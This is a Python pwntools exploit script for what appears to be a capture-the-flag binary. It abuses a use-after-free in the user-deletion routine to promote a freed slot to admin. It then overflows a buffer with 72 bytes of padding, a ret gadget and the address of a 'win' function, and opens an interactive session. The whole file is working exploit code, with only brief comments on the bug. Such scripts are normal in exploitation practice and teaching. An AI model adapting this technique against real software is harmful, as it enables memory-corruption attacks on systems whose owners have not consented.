#!/usr/bin/env python3
from pwn import *


exe = context.binary = ELF("./chall", checksec=False)
context.terminal = ["tmux", "splitw", "-h"]
context.log_level = args.LOG or "info"


def start():
    if args.REMOTE:
        host = args.HOST or "127.0.0.1"
        port = int(args.PORT or 1337)
        return remote(host, port, ssl=args.SSL, sni=host if args.SSL else None)
    if args.GDB:
        return gdb.debug([exe.path], gdbscript="b *admin_menu+0x91\nc")
    return process([exe.path])


def menu(choice):
    io.sendlineafter(b"> ", str(choice).encode())


def create(slot, username=b"user", bio=b"bio"):
    menu(1)
    io.sendlineafter(b"Slot: ", str(slot).encode())
    io.sendlineafter(b"Username: ", username)
    io.sendlineafter(b"Bio: ", bio)
    io.recvuntil(b"User created.")


def delete(slot):
    menu(2)
    io.sendlineafter(b"Slot: ", str(slot).encode())
    io.recvuntil(b"User deleted.")


def edit(slot, role, username=b"admin", bio=b"promoted"):
    menu(3)
    io.sendlineafter(b"Slot: ", str(slot).encode())
    io.sendlineafter(b"New role: ", str(role).encode())
    io.sendlineafter(b"Username: ", username)
    io.sendlineafter(b"Bio: ", bio)
    io.recvuntil(b"User updated.")


def login(slot):
    menu(4)
    io.sendlineafter(b"Slot: ", str(slot).encode())


io = start()

win = exe.sym["_Z3winv"]
ret = 0x40101A
log.info("win = %#x", win)
log.info("ret = %#x", ret)

# delete_user() frees the user but leaves users[slot] intact.
# edit_user() and login_user() then dereference that dangling pointer.
create(0, b"user0", b"bio0")
delete(0)
edit(0, 2, b"admin", b"role=2 through UAF")

login(0)
io.recvuntil(b"Leave an audit note: ")

payload = flat(
    b"A" * 72,
    ret,
    win,
)
log.info("payload length = %d", len(payload))
io.sendline(payload)

io.interactive()
